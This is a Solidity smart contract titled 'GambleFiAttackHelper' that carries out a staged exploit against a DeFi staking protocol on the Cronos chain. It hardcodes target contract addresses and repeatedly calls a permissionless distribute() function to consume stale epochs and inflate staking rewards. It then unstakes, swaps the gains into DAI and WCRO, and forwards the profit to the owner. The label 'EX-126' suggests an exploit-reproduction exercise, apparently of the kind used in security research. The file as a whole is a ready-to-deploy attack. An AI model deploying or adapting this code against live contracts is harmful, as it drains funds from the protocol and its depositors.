// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}
interface IStaking {
    function stake(uint256, address) external returns (bool);
    function claim(address) external;
    function rebase() external;
    function unstake(uint256, bool) external;
}
interface IDistributor {
    function distribute() external returns (bool);
    function nextEpochTime() external view returns (uint32);
}
interface IRouter {
    function getAmountsOut(uint256, address[] calldata) external view returns (uint256[] memory);
    function swapExactTokensForTokens(uint256, uint256, address[] calldata, address, uint256) external returns (uint256[] memory);
}

/// @title GambleFiAttackHelper (EX-126, Cronos chain id 25)
/// @notice Owner-only staged helper for the stale-epoch Distributor amplification path.
///         Stage 1 buys BETIFY, stakes, passes 3-epoch warmup and claims sBETIFY.
///         Stage 2 loops permissionless Distributor.distribute() up to 700 calls per tx (<60M block gas limit).
///         Stage 3 applies rebases, unstakes, swaps BETIFY across DAI and MMF pools, sells MMF->WCRO, and forwards proceeds to owner.
contract GambleFiAttackHelper {
    address public constant BETIFY = 0xD465b6B4937D768075414D413e981Af0b49349Cc;
    address public constant BETSLIP = 0x661AeCc6B62497cEad3d06eB4218743d55C5FA10;
    address public constant STAKING = 0x335CAC92af7015BE7802170B62Ebc4C74900484d;
    address public constant DISTRIBUTOR = 0x472B99F725A5000FF7d3CF22bc4F11c9Ec099E41;
    address public constant DAI = 0xF2001B145b43032AAF5Ee2884e456CCd805F677D;
    address public constant MMF = 0x97749c9B61F878a880DfE312d2594AE07AEd7656;
    address public constant WCRO = 0x5C7F8A570d578ED84E63fdFA7b1eE72dEae1AE23;
    address public constant ROUTER = 0x145677FC4d9b8F19B5D56d1820c48e0443049a30;

    address public immutable owner;
    uint256 public daiSpent;

    event Stage1(uint256 daiSpent, uint256 betifyBought, uint256 sbetClaimed);
    event Stage2(uint256 calls, uint32 nextEpochTime);
    event Stage3(uint256 daiOut, uint256 wcroOut);

    error NotOwner();
    error BadParams();
    error NoProfit();

    constructor() {
        owner = msg.sender;
    }

    modifier onlyOwner() {
        if (msg.sender != owner) revert NotOwner();
        _;
    }

    function _approveAll(address token, address spender) internal {
        require(IERC20(token).approve(spender, type(uint256).max), "APPROVE");
    }

    function _swap(uint256 amountIn, address tokenIn, address tokenOut, uint256 slippageBps) internal returns (uint256 out) {
        address[] memory path = new address[](2);
        path[0] = tokenIn;
        path[1] = tokenOut;
        uint256 expected = IRouter(ROUTER).getAmountsOut(amountIn, path)[1];
        uint256 minOut = (expected * (10000 - slippageBps)) / 10000;
        uint256[] memory outs = IRouter(ROUTER).swapExactTokensForTokens(amountIn, minOut, path, address(this), block.timestamp);
        out = outs[1];
    }

    /// @notice Stage 1: pull DAI, buy BETIFY, stake, pass 3-epoch warmup, claim sBETIFY.
    function stage1(uint256 buyDai, uint256 slippageBps) external onlyOwner {
        if (buyDai == 0 || slippageBps > 500) revert BadParams();
        daiSpent = buyDai;
        require(IERC20(DAI).transferFrom(owner, address(this), buyDai), "DAI_PULL");
        _approveAll(DAI, ROUTER);
        _swap(buyDai, DAI, BETIFY, slippageBps);
        uint256 bought = IERC20(BETIFY).balanceOf(address(this));
        _approveAll(BETIFY, STAKING);
        require(IStaking(STAKING).stake(bought, address(this)), "STAKE");
        IStaking(STAKING).rebase();
        IStaking(STAKING).rebase();
        IStaking(STAKING).rebase();
        IStaking(STAKING).claim(address(this));
        uint256 sbet = IERC20(BETSLIP).balanceOf(address(this));
        require(sbet > 0, "NO_SBET");
        emit Stage1(buyDai, bought, sbet);
    }

    /// @notice Stage 2: consume stale Distributor epochs. Cap 700 calls per tx to stay below 60M block gas limit.
    function stage2(uint256 count) external onlyOwner {
        if (count == 0 || count > 700) revert BadParams();
        for (uint256 i = 0; i < count; i++) {
            IDistributor(DISTRIBUTOR).distribute();
        }
        emit Stage2(count, IDistributor(DISTRIBUTOR).nextEpochTime());
    }

    /// @notice Stage 3: rebase x2, unstake all sBETIFY, partition BETIFY between DAI and MMF pools, realize MMF->WCRO, forward all proceeds.
    function stage3(uint256 mmfFracBps, uint256 slippageBps) external onlyOwner {
        if (mmfFracBps > 10000 || slippageBps > 500) revert BadParams();
        IStaking(STAKING).rebase();
        IStaking(STAKING).rebase();
        uint256 sbet = IERC20(BETSLIP).balanceOf(address(this));
        require(sbet > 0, "NO_SBET");
        _approveAll(BETSLIP, STAKING);
        IStaking(STAKING).unstake(sbet, false);
        uint256 amount = IERC20(BETIFY).balanceOf(address(this));
        require(amount > 0, "NO_BETIFY");
        uint256 toMmf = (amount * mmfFracBps) / 10000;
        uint256 toDai = amount - toMmf;
        _approveAll(BETIFY, ROUTER);
        if (toDai > 0) _swap(toDai, BETIFY, DAI, slippageBps);
        if (toMmf > 0) {
            _swap(toMmf, BETIFY, MMF, slippageBps);
            uint256 mmfBal = IERC20(MMF).balanceOf(address(this));
            _approveAll(MMF, ROUTER);
            _swap(mmfBal, MMF, WCRO, slippageBps);
        }
        uint256 daiBal = IERC20(DAI).balanceOf(address(this));
        uint256 wcroBal = IERC20(WCRO).balanceOf(address(this));
        if (daiBal <= daiSpent) revert NoProfit();
        require(IERC20(DAI).transfer(owner, daiBal), "DAI_OUT");
        if (wcroBal > 0) require(IERC20(WCRO).transfer(owner, wcroBal), "WCRO_OUT");
        emit Stage3(daiBal, wcroBal);
    }

    /// @notice Recover tokens accidentally left in the helper (owner only).
    function sweep(address token) external onlyOwner {
        uint256 bal = IERC20(token).balanceOf(address(this));
        if (bal > 0) require(IERC20(token).transfer(owner, bal), "SWEEP");
    }
}
